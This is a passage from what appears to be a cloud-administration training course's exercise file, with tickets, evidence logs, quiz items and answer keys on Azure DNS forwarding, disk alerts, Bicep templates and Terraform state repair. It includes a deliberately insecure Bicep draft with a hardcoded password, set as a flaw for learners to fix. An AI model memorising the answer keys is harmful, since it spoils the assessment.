        answer: ["oidc", "ttl", "input"],
        explanation:
          "Lesson 3: use OIDC and a narrow scope, give development environments a time to live and a budget, and treat inputs as untrusted. A pipeline with wide permissions can be abused by changing its inputs, and environments without expiry pile up.",
      },
      {
        id: "scorecard",
        kind: "multi",
        lesson: 5,
        prompt: "Priya asks how to read the first-month scorecard. Which statements are right? Choose all that apply.",
        options: [
          { id: "baseline", label: "The Before column is a baseline, so the improvement from 4 days to 25 minutes can be shown." },
          { id: "slo", label: "The platform is a service, so the 94% workflow success rate should be compared with a target such as 99%." },
          { id: "goodhart", label: "Ranking individual developers by deployments and paying a bonus on it invites Goodhart's law; use the numbers to find problems in the system, not to judge people." },
          { id: "templates", label: "The best measure of success is the number of templates the platform team has published." },
          { id: "survey", label: "Survey comments can be ignored when the numbers look good." },
        ],
        answer: ["baseline", "slo", "goodhart"],
        explanation:
          "Lesson 5: record a baseline, give the platform SLOs, and avoid comparing individual developers, because a measure that becomes a target stops being a good measure. Activity such as templates published says little, and survey comments show friction the numbers hide.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "enterprise-network-architecture",
    slug: "resolve-private-names-from-the-office",
    ticket: {
      id: "INC-3039",
      title: "Resolve Private Names From the Office",
      priority: "High",
      from: "Marcus Webb, IT Manager",
      request:
        "Our storage accounts now have private endpoints, but office users still get the public address when they look up stshopdata.blob.core.windows.net and the files will not open. The VPN works. Design the DNS forwarding that makes the private names resolve from the office, without breaking anything else.",
      requirements: [
        "Office users get the private address",
        "Azure machines can still resolve corp.example.com",
        "No DNS servers on VMs",
        "Document the design",
      ],
    },
    evidence: [
      {
        id: "layout",
        title: "The network today",
        kind: "table",
        body:
          "Network            Range            Notes\n-----------------  ---------------  --------------------------------------------\nvnet-hub           10.10.0.0/16     VPN gateway; subnet snet-dns-in 10.10.4.0/28 (empty)\nvnet-spoke-shop    10.20.0.0/16     Peered to the hub; holds the private endpoints\nOffice             192.168.0.0/16   DNS server 192.168.10.10, domain corp.example.com\n\nPrivate DNS zone privatelink.blob.core.windows.net is linked to vnet-spoke-shop only.",
      },
      {
        id: "lookups",
        title: "The same lookup from two places",
        kind: "log",
        body:
          "From a VM in vnet-spoke-shop:\nPS> Resolve-DnsName stshopdata.blob.core.windows.net\nstshopdata.blob.core.windows.net  CNAME  stshopdata.privatelink.blob.core.windows.net\nstshopdata.privatelink.blob.core.windows.net  A  10.20.3.6\n\nFrom an office PC:\nPS> Resolve-DnsName stshopdata.blob.core.windows.net\nstshopdata.blob.core.windows.net  A  198.51.100.77",
      },
      {
        id: "marcus",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: DNS from the office\n\nHi,\nI do not want to build DNS servers on VMs just for this, and I do not want the office to lose the ability to look up Azure private names when we add the next storage account. The Azure machines also need to find our domain controllers by name.\nThanks, Marcus",
      },
    ],
    parts: [
      {
        id: "parts",
        kind: "table",
        lesson: 3,
        prompt: "Match each job to the part of the DNS design that does it.",
        columns: ["Job", "Component"],
        rows: [
          { id: "inb", label: "Receives queries forwarded from the office DNS server", cells: [{ id: "inb", column: "Component" }] },
          { id: "outb", label: "Sends Azure queries for corp.example.com to the office", cells: [{ id: "outb", column: "Component" }] },
          { id: "zone", label: "Holds the record that points to the private IP", cells: [{ id: "zone", column: "Component" }] },
          { id: "rules", label: "Lists which domain names go to which DNS servers", cells: [{ id: "rules", column: "Component" }] },
        ],
        options: [
          { id: "inbound", label: "Inbound endpoint" },
          { id: "outbound", label: "Outbound endpoint" },
          { id: "pdz", label: "Private DNS zone" },
          { id: "ruleset", label: "DNS forwarding ruleset" },
          { id: "azdns", label: "Azure-provided DNS at 168.63.129.16" },
        ],
        answer: { inb: "inbound", outb: "outbound", zone: "pdz", rules: "ruleset" },
        explanation:
          "Lesson 3: the inbound endpoint is the private IP that on-premises servers forward to, the outbound endpoint and its ruleset send Azure queries elsewhere, and the private DNS zone is where the privatelink record lives. The Azure-provided address is not any of these.",
      },
      {
        id: "why",
        kind: "single",
        lesson: 3,
        prompt: "The VPN works, yet the office gets the public address. Why?",
        options: [
          { id: "a", label: "The office DNS server answers from its own knowledge or from the internet and never asks a resolver that can see the private DNS zone." },
          { id: "b", label: "The VPN blocks private IP addresses." },
          { id: "c", label: "Private endpoints only work for machines in the same virtual network." },
          { id: "d", label: "The storage account has two names and the office uses the wrong one." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a private DNS zone answers only to linked virtual networks, and Azure-provided DNS cannot be reached from outside Azure. Something has to carry the office's queries into a network that can see the zone.",
      },
      {
        id: "forward",
        kind: "single",
        lesson: 3,
        prompt: "What should the conditional forwarder on the office DNS server (192.168.10.10) be? The inbound endpoint will have the address 10.10.4.4.",
        options: [
          { id: "a", label: "Domain blob.core.windows.net, forwarded to 10.10.4.4" },
          { id: "b", label: "Domain privatelink.blob.core.windows.net, forwarded to 10.10.4.4" },
          { id: "c", label: "Domain blob.core.windows.net, forwarded to 168.63.129.16" },
          { id: "d", label: "Domain stshopdata.blob.core.windows.net, forwarded to the storage account's public IP" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the application asks for the public name, so the office forwards the public zone name, and it forwards to the inbound endpoint's private address. The resolver then follows the privatelink alias. 168.63.129.16 cannot be reached from the office.",
      },
      {
        id: "azure",
        kind: "multi",
        lesson: 3,
        prompt: "What must be in place on the Azure side? Choose all that apply.",
        options: [
          { id: "subnet", label: "The inbound endpoint sits in its own dedicated subnet (snet-dns-in)" },
          { id: "link", label: "The private DNS zone is linked to vnet-hub, the network that holds the resolver" },
          { id: "path", label: "The VPN route and the security rules allow DNS (UDP and TCP 53) to the inbound endpoint" },
          { id: "shared", label: "The inbound endpoint is placed in the existing management subnet to save addresses" },
          { id: "spokeonly", label: "The zone stays linked to the spoke only, because that is where the endpoints are" },
          { id: "vm", label: "A DNS server VM is built in the hub as well, just in case" },
        ],
        answer: ["subnet", "link", "path"],
        explanation:
          "Lesson 3: endpoints need dedicated subnets, the resolver can only use zones linked to its own network, and the office's queries need a path that carries port 53. A VM is exactly what Marcus asked not to build.",
      },
      {
        id: "return",
        kind: "single",
        lesson: 3,
        prompt: "Azure machines must still find domain controllers by name. What carries those queries to the office?",
        options: [
          { id: "a", label: "An outbound endpoint and a forwarding ruleset with a rule sending corp.example.com to 192.168.10.10, linked to the virtual networks that need it." },
          { id: "b", label: "A second inbound endpoint pointing at the office." },
          { id: "c", label: "A host file on each Azure VM." },
          { id: "d", label: "Nothing. Azure-provided DNS already knows the office domain." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the outbound endpoint plus a ruleset forwards named domains from Azure to other DNS servers, and every linked network uses it without per-VM settings.",
      },
      {
        id: "loop",
        kind: "single",
        lesson: 3,
        prompt:
          "A teammate adds a ruleset rule sending blob.core.windows.net from Azure to the office DNS server, while the office server already forwards that same name to the inbound endpoint. What happens to the lookups?",
        options: [
          { id: "a", label: "A forwarding loop: the two sides pass the query back and forth until it times out. Remove the rule from the ruleset." },
          { id: "b", label: "Nothing, the second rule is ignored." },
          { id: "c", label: "The lookups get faster because two servers answer." },
          { id: "d", label: "The office gets the public address again but everything else works." },
        ],
        answer: "a",
        explanation:
          "Lesson 3 warns about this mistake. Each side forwards the name to the other, so nobody answers. Only send a name in one direction.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put the work in a sensible order.",
        items: [
          { id: "forwarder", label: "Add the conditional forwarder on the office DNS server" },
          { id: "test", label: "Resolve the storage name from an office PC and from an Azure VM and compare the answers" },
          { id: "subnet", label: "Create the dedicated subnet and the resolver with its inbound endpoint in the hub" },
          { id: "record", label: "Record the endpoint IP, the forwarders and who owns the office DNS server" },
          { id: "link", label: "Link the private DNS zone to the hub network" },
        ],
        answer: ["subnet", "link", "forwarder", "test", "record"],
        explanation:
          "Lesson 3: build the resolver and make sure it can see the zone before pointing the office at it, then test from both sides and write it down so the next change is not a surprise.",
      },
      {
        id: "aws",
        kind: "single",
        lesson: 5,
        prompt: "A sister company solves the same problem in AWS. Which pieces do the equivalent jobs?",
        options: [
          { id: "a", label: "A Route 53 Resolver inbound endpoint for the office's queries, with interface endpoints that have private DNS enabled." },
          { id: "b", label: "A Transit Gateway route table with a propagation rule." },
          { id: "c", label: "A gateway endpoint for S3 attached to the route table." },
          { id: "d", label: "A VPC peering connection between the VPC and the office." },
        ],
        answer: "a",
        explanation:
          "Lessons 3 and 5: Route 53 Resolver has inbound and outbound endpoints like Azure's private resolver, and interface endpoints with private DNS supply the private answers. Transit Gateway and peering carry traffic, not names.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "alerts-and-action-groups",
    slug: "get-alerted-before-the-disk-fills",
    ticket: {
      id: "INC-3043",
      title: "Get Alerted Before the Disk Fills",
      priority: "High",
      from: "Daniel Reyes, Finance Analyst",
      request:
        "The reporting server died overnight and we only found out at 9am when Finance could not run month-end reports. IT says the data disk filled up. Please make sure we are warned well before that happens, that the right person is woken only when it is truly urgent, and that we are not flooded with noise. Prove it works before you close this.",
      requirements: [
        "Use the evidence on this page: Daniel's note, the incident timeline, the disk readings and the current alert settings.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Daniel's note",
        kind: "email",
        body:
          "Subject: Reporting server outage\n\nHi,\nWe lost the whole morning. Nobody knew the reporting server was in trouble until staff started to complain. We would like a heads-up when the disk is getting full, and a proper wake-up call if it is nearly full. Please do not copy the old setup, which emails one person who is often on leave.\nThanks, Daniel",
      },
      {
        id: "timeline",
        title: "Incident timeline",
        kind: "log",
        body:
          "Time   Event\n21:40  Month-end export starts writing 6 GB per hour to the data disk\n01:10  Data disk reaches 80% used\n03:30  Data disk reaches 90% used\n05:05  Data disk full, reporting service stops\n09:00  First user complaint reaches the service desk\n\nNo alert existed for the data disk.",
      },
      {
        id: "alerts",
        title: "Current alert settings",
        kind: "table",
        body:
          "Rule | Condition | Notifies\nCPU above 90% for 5 minutes | Fired 140 times last month, 2 needed action | Alex's personal mailbox\nVM restarted | Fired 4 times | Alex's personal mailbox and the team chat and a ticket\nData disk | none | nobody",
      },
      {
        id: "oncall",
        title: "On-call arrangement",
        kind: "note",
        body:
          "Primary on-call: Priya Nair (email and SMS)\nBackup on-call: Samuel Okoye (email)\nIT team shared mailbox: it-team@example.com\nPatching window: Saturday 22:00 to 02:00, reporting server restarts expected",
      },
    ],
    parts: [
      {
        id: "type",
        kind: "single",
        lesson: 2,
        prompt: "Which kind of alert rule is the right choice for \"data disk is 80% used\"?",
        options: [
          { id: "metric", label: "A metric alert with a static threshold, because it is a number crossing a hard limit" },
          { id: "log", label: "A log alert that runs a query, because it is more flexible" },
          { id: "activity", label: "An activity log alert, because the disk is a resource" },
          { id: "dynamic", label: "A dynamic threshold, because the disk follows a daily pattern" },
        ],
        answer: "metric",
        explanation:
          "Lesson 2: a number crossing a line is a metric alert, which is faster and cheaper than a log alert. Lesson 6 adds that hard limits such as a full disk use a static threshold, and dynamic thresholds suit traffic-like metrics.",
      },
      {
        id: "rules",
        kind: "table",
        lesson: 1,
        prompt: "Choose the right severity and notification for each of the two disk rules. Severity 1 means a service is about to go down; severity 2 needs action the same day.",
        columns: ["Rule", "Setting"],
        rows: [
          { id: "r80", label: "Data disk above 80% used", cells: [{ id: "r80-v", column: "Setting" }] },
          { id: "r90", label: "Data disk above 90% used", cells: [{ id: "r90-v", column: "Setting" }] },
          { id: "rvm", label: "VM restarted (no action needed in most cases)", cells: [{ id: "rvm-v", column: "Setting" }] },
        ],
        options: [
          { id: "sev2", label: "Severity 2: email and team chat, during working hours" },
          { id: "sev1", label: "Severity 1: email and SMS to on-call, at any hour" },
          { id: "ticket", label: "Severity 3: a ticket only" },
        ],
        answer: { "r80-v": "sev2", "r90-v": "sev1", "rvm-v": "ticket" },
        explanation:
          "Lessons 1, 3 and 4: warn at 80% in working hours because it will become an outage soon, page on-call at 90% because the service is about to fail, and give low-value events like a restart a ticket. Marking everything critical means nothing is.",
      },
      {
        id: "group",
        kind: "multi",
        lesson: 3,
        prompt: "Choose everything the new action group for the on-call path should do.",
        options: [
          { id: "recv", label: "Include Priya's email and SMS and Samuel's email as receivers, not one person's personal mailbox" },
          { id: "shared", label: "Be reusable, so many alert rules point at the one group" },
          { id: "test", label: "Be tested with Test action group so delivery is confirmed" },
          { id: "personal", label: "Send only to Alex's personal mailbox, because Alex wrote the old rules" },
          { id: "restart", label: "Automatically restart the reporting server when the alert fires" },
        ],
        answer: ["recv", "shared", "test"],
        explanation:
          "Lesson 3: an action group is a reusable list of receivers, an on-call plan needs more than one person, and the notification path must be tested. Do not automate a fix you do not understand, and one personal mailbox is not an on-call plan.",
      },
      {
        id: "noise",
        kind: "single",
        lesson: 5,
        prompt: "The old CPU rule fired 140 times last month and was acted on twice. What should you do with it?",
        options: [
          { id: "tune", label: "Lengthen the window or require several datapoints so a brief spike does not alert, using real data" },
          { id: "off", label: "Turn it off and replace it with nothing" },
          { id: "more", label: "Send it to five more channels so someone sees it" },
          { id: "keep", label: "Leave it; more alerts mean more safety" },
        ],
        answer: "tune",
        explanation:
          "Lesson 5: alert fatigue teaches people to ignore alerts. Fix noise by lengthening the window, requiring several datapoints or tuning the threshold from real data. Turning it off with no replacement is a common mistake.",
      },
      {
        id: "maint",
        kind: "single",
        lesson: 6,
        prompt: "The reporting server restarts during Saturday's patching window, 22:00 to 02:00. How should you stop pages during the window without editing every rule?",
        options: [
          { id: "apr", label: "An alert processing rule scoped to that resource group that removes action groups for that window only" },
          { id: "delete", label: "Delete the alert rules and recreate them on Monday" },
          { id: "nolimit", label: "Create a processing rule for the whole subscription with no end time" },
          { id: "sev", label: "Raise every rule to severity 0 for the weekend" },
        ],
        answer: "apr",
        explanation:
          "Lesson 6: an alert processing rule can suppress notifications for a set scope and a start and end time, so it expires by itself. Suppressed alerts still fire and are listed, so you can review them afterwards. An open-ended or wide rule leaves alerting off.",
      },
      {
        id: "verify",
        kind: "order",
        lesson: 5,
        prompt: "Put the steps to prove the alerting works in order.",
        items: [
          { id: "review", label: "Review the first month: which alerts fired, which led to action, and fix the noisiest" },
          { id: "create", label: "Create the 80% and 90% disk alert rules pointing at the right action groups" },
          { id: "tell", label: "Tell the on-call team that a test is planned" },
          { id: "trigger", label: "Trigger a test, such as lowering the threshold in a test environment, and confirm the rule fires" },
          { id: "confirm", label: "Confirm the email and SMS actually arrive with the right person" },
        ],
        answer: ["create", "tell", "trigger", "confirm", "review"],
        explanation:
          "Lesson 5: test before you rely on an alert. Build the rules, warn the team, trigger the rule and confirm that the full path from rule to notification to human works, then keep reviewing the alerts so the noisy ones get fixed.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "infrastructure-as-code-with-arm-and-bicep",
    slug: "rebuild-the-environment-from-a-template",
    ticket: {
      id: "REQ-3045",
      title: "Rebuild an Environment from a Template",
      priority: "Normal",
      from: "Jamal Okafor, Developer",
      request:
        "Can we deploy the test environment with one command instead of two hours of clicking? It needs a storage account and a VM, the names must change per environment, and I want to be able to run it again and trust it.",
      requirements: [
        "Storage account and VM, described as code.",
        "Parameters for names, no secrets in the files.",
        "Repeatable: a second run changes nothing.",
        "Stored in version control and previewed before it is applied.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Jamal's note",
        kind: "email",
        body:
          "Subject: Test environment\n\nEvery sprint I rebuild rg-erp-test by hand in the portal: storage account, VM, the lot. Last time I mistyped the storage name and nobody noticed for a day. Last month somebody changed the storage TLS setting in the portal and we never knew. I have started a Bicep file. I also have a deploy script that runs az commands one after another, but it fails if I run it twice.\nJamal",
      },
      {
        id: "draft",
        title: "Jamal's first draft, main.bicep",
        kind: "log",
        body:
          "resource stg 'Microsoft.Storage/storageAccounts@2023-05-01' = {\n  name: 'ERP-Test-Storage'\n  location: 'uksouth'\n  sku: {\n    name: 'Standard_LRS'\n  }\n  kind: 'StorageV2'\n}\n\nparam adminPassword string = 'Welcome123!'",
      },
      {
        id: "error",
        title: "First deployment attempt",
        kind: "log",
        body:
          "$ az deployment group create --name deploy-test-001 --resource-group rg-erp-test --template-file main.bicep\n\n{\n  \"code\": \"DeploymentFailed\",\n  \"message\": \"At least one resource deployment operation failed. Please list deployment operations for details.\"\n}\n\n$ az deployment operation group list --resource-group rg-erp-test --name deploy-test-001 --query \"[?properties.provisioningState=='Failed'].properties.statusMessage\"\n\"Storage account name must be between 3 and 24 characters in length and use numbers and lower-case letters only.\"",
      },
      {
        id: "whatif",
        title: "What-if for the proposed template against rg-erp-test",
        kind: "log",
        body:
          "Scope: /subscriptions/<sub-id>/resourceGroups/rg-erp-test\n\n  + Create   Microsoft.Compute/virtualMachines/vm-erp-test\n  ~ Modify   Microsoft.Storage/storageAccounts/sterptest001\n             ~ properties.minimumTlsVersion: \"TLS1_0\" => \"TLS1_2\"\n  - Delete   Microsoft.Storage/storageAccounts/sterpdata01\n\nResource changes: 1 to create, 1 to modify, 1 to delete.",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "multi",
        lesson: 1,
        prompt: "Which problems from Jamal's note does a template kept in Git solve?",
        options: [
          { id: "a", label: "A mistyped name: the name is written once, reviewed and reused." },
          { id: "b", label: "The portal change nobody knew about: the template is the source of truth, so the difference can be seen and corrected." },
          { id: "c", label: "Two hours of clicking: one command deploys the same environment every time." },
          { id: "d", label: "The need for an Azure subscription." },
          { id: "e", label: "Resource names having to be globally unique." },
        ],
        answer: ["a", "b", "c"],
        explanation:
          "Lesson 1: repeatable, reviewable and versioned environments, with less drift. A template does not remove the subscription or the uniqueness rule for names.",
      },
      {
        id: "style",
        kind: "single",
        lesson: 1,
        prompt: "Jamal's az script fails when it is run twice. Which approach is idempotent?",
        options: [
          { id: "a", label: "A declarative Bicep template: it describes the end state, so running it again leaves the same state." },
          { id: "b", label: "A longer script of az commands run one after another." },
          { id: "c", label: "Deleting the resource group first every time, by hand." },
          { id: "d", label: "Running the script until it stops failing." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: declarative IaC says what should exist and the platform works out how to get there, so a second run should report no changes. Step lists do not say what should exist.",
      },
      {
        id: "draft",
        kind: "table",
        lesson: 2,
        prompt: "Review the draft main.bicep. Give each problem its fix.",
        columns: ["Fix"],
        rows: [
          { id: "r1", label: "name: 'ERP-Test-Storage' failed with a name error", cells: [{ id: "r1c", column: "Fix" }] },
          { id: "r2", label: "The name and location are typed in, so a second environment would collide", cells: [{ id: "r2c", column: "Fix" }] },
          { id: "r3", label: "param adminPassword string = 'Welcome123!'", cells: [{ id: "r3c", column: "Fix" }] },
        ],
        options: [
          { id: "lower", label: "Use 3 to 24 lowercase letters and numbers only, for example built with toLower and take" },
          { id: "params", label: "Make them parameters, with the values in a parameter file for each environment" },
          { id: "secure", label: "Mark it @secure(), remove the default and supply it at deployment, ideally from Key Vault" },
          { id: "api", label: "Change the API version" },
        ],
        answer: { r1c: "lower", r2c: "params", r3c: "secure" },
        explanation:
          "Lessons 2 and 3: storage account names must be 3 to 24 lowercase letters and numbers, values that change per environment belong in parameters, and a secret must never be a default in a file in Git.",
      },
      {
        id: "name",
        kind: "single",
        lesson: 3,
        prompt: "Which variable gives a valid, repeatable, globally unique storage name for each environment?",
        options: [
          { id: "a", label: "var storageName = take(toLower('st${appName}${environment}${uniqueString(resourceGroup().id)}'), 24)" },
          { id: "b", label: "var storageName = '${appName}-${environment}-storage'" },
          { id: "c", label: "var storageName = toUpper(appName)" },
          { id: "d", label: "var storageName = 'sterptest'" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: toLower and take keep the name valid and within 24 characters, and uniqueString gives a repeatable suffix for global uniqueness. Hyphens, capitals and a fixed name fail or collide.",
      },
      {
        id: "preview",
        kind: "table",
        lesson: 4,
        prompt: "Read the what-if output. For each line, decide what you do.",
        columns: ["Decision"],
        rows: [
          { id: "w1", label: "Create vm-erp-test", cells: [{ id: "w1c", column: "Decision" }] },
          { id: "w2", label: "Modify sterptest001: minimumTlsVersion TLS1_0 to TLS1_2", cells: [{ id: "w2c", column: "Decision" }] },
          { id: "w3", label: "Delete sterpdata01, which is not in the template", cells: [{ id: "w3c", column: "Decision" }] },
        ],
        options: [
          { id: "expected", label: "Expected: this is the point of the template" },
          { id: "fix", label: "Expected, and it corrects the drift from the portal change" },
          { id: "stop", label: "Stop: find out why before anything is deployed" },
        ],
        answer: { w1c: "expected", w2c: "fix", w3c: "stop" },
        explanation:
          "Lessons 4 and 6: read what-if like a code review. A delete you did not expect is a reason to stop. It usually means complete mode, or a resource group that holds things the template does not know about.",
      },
      {
        id: "deploy",
        kind: "single",
        lesson: 4,
        prompt: "Which command deploys main.bicep to rg-erp-test with the test values after the preview looks right?",
        options: [
          { id: "a", label: "az deployment group create --name deploy-test-001 --resource-group rg-erp-test --template-file main.bicep --parameters main.bicepparam" },
          { id: "b", label: "az deployment sub create --template-file main.bicep" },
          { id: "c", label: "az group create --name rg-erp-test --template-file main.bicep" },
          { id: "d", label: "az bicep build --file main.bicep" },
        ],
        answer: "a",
        explanation:
          "Lessons 4 and 6: a resource group deployment uses az deployment group. The sub scope needs a --location and a subscription-level file, and az bicep build only produces the ARM JSON without deploying anything.",
      },
      {
        id: "errors",
        kind: "order",
        lesson: 5,
        prompt: "The first deployment failed with DeploymentFailed. Put the response in order.",
        items: [
          { id: "redeploy", label: "Redeploy and confirm a second run shows no changes" },
          { id: "ops", label: "List the failed deployment operations and read the inner status message" },
          { id: "fix", label: "Fix the template (the name), not the live resource" },
          { id: "note", label: "Write the cause and the fix in the ticket" },
          { id: "top", label: "Notice the top-level message only says the deployment failed" },
        ],
        answer: ["top", "ops", "fix", "note", "redeploy"],
        explanation:
          "Lesson 5: the top-level message is rarely the cause, so read the failed operation. Fix the template rather than patching resources by hand, record it, then redeploy and check that a second run changes nothing.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "infrastructure-as-code-at-scale",
    slug: "recover-from-a-broken-terraform-state",
    ticket: {
      id: "INC-3056",
      title: "Recover From a Broken Terraform State",
      priority: "High",
      from: "Priya Nair, Platform Lead",
      request:
        "A teammate's Terraform state got out of sync and the next plan wants to recreate production resources. Repair the state safely before anyone applies anything. The real resources must not be touched.",
      requirements: [
        "Use the evidence on this page: the failed run, the plan output and the state listing.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "Terraform cannot run inside CyberDrill, so you choose the right commands and reading here; nothing is executed.",
      ],
    },
    evidence: [
      {
        id: "error",
        title: "Pipeline run that failed this morning",
        kind: "log",
        body:
          "$ terraform plan\n\nError: Error acquiring the state lock\n\nError message: state blob is already locked\nLock Info:\n  ID:        3f1c9a52-8d7e-4b0a-9c6e-1d2f5a7b8c90\n  Path:      tfstate/network-prod.tfstate\n  Operation: OperationTypeApply\n  Who:       build-agent-04\n  Created:   2026-12-18 22:14:09 UTC\n\nThe pipeline log shows the apply on build-agent-04 was killed when the agent was recycled at 22:15 UTC. No other run is listed for network-prod.",
      },
      {
        id: "plan",
        title: "Plan after the lock was released",
        kind: "log",
        body:
          "  # azurerm_storage_account.logs will be destroyed\n  - resource \"azurerm_storage_account\" \"logs\" { name = \"stlogsprod001\" ... }\n\n  # azurerm_storage_account.logs_archive will be created\n  + resource \"azurerm_storage_account\" \"logs_archive\" { name = \"stlogsprod001\" ... }\n\n  # azurerm_resource_group.legacy will be created\n  + resource \"azurerm_resource_group\" \"legacy\" { name = \"rg-legacy\" ... }\n\n  # azurerm_sql_database.orders must be replaced\n-/+ resource \"azurerm_sql_database\" \"orders\" {\n      ~ collation = \"SQL_Latin1_General_CP1_CI_AS\" -> \"Latin1_General_100_CI_AS\" # forces replacement\n    }\n\nPlan: 3 to add, 0 to change, 2 to destroy.",
      },
      {
        id: "state",
        title: "terraform state list and what changed",
        kind: "note",
        body:
          "azurerm_resource_group.main\nazurerm_virtual_network.main\nazurerm_storage_account.logs\nazurerm_sql_database.orders\n\nA teammate renamed the code block azurerm_storage_account.logs to azurerm_storage_account.logs_archive in a pull request. The storage account stlogsprod001 is running in Azure with live logs. The resource group rg-legacy was created by hand in the portal two years ago and holds a running VM; nobody ever added it to the code. The orders database collation was changed in the code by mistake and must stay as it is in Azure.",
      },
      {
        id: "backend",
        title: "Where state lives",
        kind: "table",
        body:
          "Item | Value\nBackend | azurerm, storage account sttfstate001, container tfstate, key network-prod.tfstate\nBlob versioning on the container | Enabled\nAuthentication | Entra ID (use_azuread_auth = true)\nTerraform version | 1.9",
      },
    ],
    parts: [
      {
        id: "lock",
        kind: "single",
        lesson: 2,
        prompt: "The lock is left by an apply that was killed. What is the safe way to release it?",
        options: [
          { id: "a", label: "Confirm no run is active for network-prod, then run terraform force-unlock with the lock ID from the error message." },
          { id: "b", label: "Delete the whole state blob so the lock goes away." },
          { id: "c", label: "Run terraform apply again immediately to override the lock." },
          { id: "d", label: "Edit the state file by hand to remove the lock information." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a crashed run can leave a lock. After you confirm nobody else is running, release it with force-unlock and the lock ID. Force-unlocking while someone's apply is still running, deleting the state or editing it by hand are the mistakes the lesson warns about.",
      },
      {
        id: "backup",
        kind: "single",
        lesson: 2,
        prompt: "Before any repair, how do you keep a way back if a state command goes wrong?",
        options: [
          { id: "a", label: "Rely on blob versioning of the state container, which can restore an earlier version of the state file." },
          { id: "b", label: "Nothing is needed because state commands never change anything." },
          { id: "c", label: "Commit the state file to Git as a backup." },
          { id: "d", label: "Run terraform destroy first so there is nothing left to break." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: blob versioning on the state container lets you roll a bad change back to an earlier version. State can hold secrets, so it must never be committed to Git, and destroy would delete the real resources.",
      },
      {
        id: "diagnose",
        kind: "table",
        lesson: 3,
        prompt: "Read the plan and the notes. Pick the cause for each unexpected line.",
        columns: ["Cause"],
        rows: [
          { id: "r1", label: "Destroy of azurerm_storage_account.logs and create of logs_archive (same name)", cells: [{ id: "r1c", column: "Cause" }] },
          { id: "r2", label: "Create of azurerm_resource_group.legacy (rg-legacy)", cells: [{ id: "r2c", column: "Cause" }] },
          { id: "r3", label: "azurerm_sql_database.orders must be replaced (collation forces replacement)", cells: [{ id: "r3c", column: "Cause" }] },
        ],
        options: [
          { id: "rename", label: "A code block was renamed, so state still tracks the old address" },
          { id: "unmanaged", label: "A real resource that was never attached to state" },
          { id: "codeerror", label: "The code now asks for a change that forces replacement" },
          { id: "lockissue", label: "The leftover lock corrupted the file" },
        ],
        answer: { r1c: "rename", r2c: "unmanaged", r3c: "codeerror" },
        explanation:
          "Lessons 2 and 3: a rename in code without a record in state looks like destroy plus create; a resource made by hand is not in state, so it looks new; and the words forces replacement mean the change would delete and rebuild the resource, which for a database is data loss.",
      },
      {
        id: "fix",
        kind: "table",
        lesson: 2,
        prompt: "Choose the right repair for each problem, so the real resources are never touched.",
        columns: ["Repair"],
        rows: [
          { id: "f1", label: "Storage account logs renamed to logs_archive in code", cells: [{ id: "f1c", column: "Repair" }] },
          { id: "f2", label: "rg-legacy exists in Azure but not in state", cells: [{ id: "f2c", column: "Repair" }] },
          { id: "f3", label: "Orders database collation changed in code by mistake", cells: [{ id: "f3c", column: "Repair" }] },
        ],
        options: [
          { id: "moved", label: "Add a moved block (or run terraform state mv) from the old address to the new one" },
          { id: "import", label: "Add an import block with the resource ID, then review the plan" },
          { id: "revert", label: "Revert the collation line in the code to match Azure" },
          { id: "staterm", label: "Run terraform state rm on the resource" },
        ],
        answer: { f1c: "moved", f2c: "import", f3c: "revert" },
        explanation:
          "Lesson 2: a moved block or state mv records a rename so nothing is destroyed; an import block attaches an existing resource to state. Lesson 3: when the code is what is wrong, you fix the code and the plan stops asking for replacement. state rm would leave a running resource unmanaged.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put the safe recovery routine in order.",
        items: [
          { id: "apply", label: "Apply exactly the saved plan file" },
          { id: "unlock", label: "Confirm the apply is dead and force-unlock with the lock ID" },
          { id: "review", label: "Read the new plan, starting with any destroy or replacement lines, and confirm it is empty or expected" },
          { id: "repair", label: "Add the moved and import blocks and fix the collation in code" },
          { id: "save", label: "Run terraform plan -out=tfplan and show it" },
        ],
        answer: ["unlock", "repair", "save", "review", "apply"],
        explanation:
          "Lessons 2 and 3: release the stale lock, repair the link between code and reality, save the plan, review destroys first, and only then apply the plan you reviewed. Re-running plan between review and apply risks applying something different.",
      },
      {
        id: "prevent",
        kind: "multi",
        lesson: 3,
        prompt: "Which changes stop this happening again?",
        options: [
          { id: "a", label: "Run terraform plan -refresh-only -detailed-exitcode nightly, so exit code 2 on a night with no merged code reports drift." },
          { id: "b", label: "Add prevent_destroy = true to the production database and storage resources." },
          { id: "c", label: "Keep state in a local file on each engineer's laptop." },
          { id: "d", label: "Use lifecycle ignore_changes on every argument so plans are always empty." },
          { id: "e", label: "Require a reviewer to read the saved plan, destroy lines first, before every apply." },
        ],
        answer: ["a", "b", "e"],
        explanation:
          "Lessons 2 and 3: scheduled drift checks, prevent_destroy on critical resources and a reviewed saved plan all catch this early. Local state breaks teams, and ignoring every argument means Terraform no longer manages anything real.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "secure-cicd-pipelines-for-infrastructure",
    slug: "stop-the-pipeline-leaking-deploy-rights",
    ticket: {
      id: "REQ-3056",
      title: "Stop the Pipeline Leaking Deploy Rights",
      priority: "High",
      from: "Dr Okafor, Head of Platform Engineering",
      request:
        "The audit says our infrastructure pipeline uses a long-lived credential and any contributor can trigger a production apply. Please work out what is wrong in the current setup, fix the sign-in, the approvals, the plan and apply split and the workflow itself, and tell me how changes should reach production.",
      requirements: [
        "Use the evidence on this page: the audit finding, the current workflow, the federated credential settings and the branch and environment settings.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
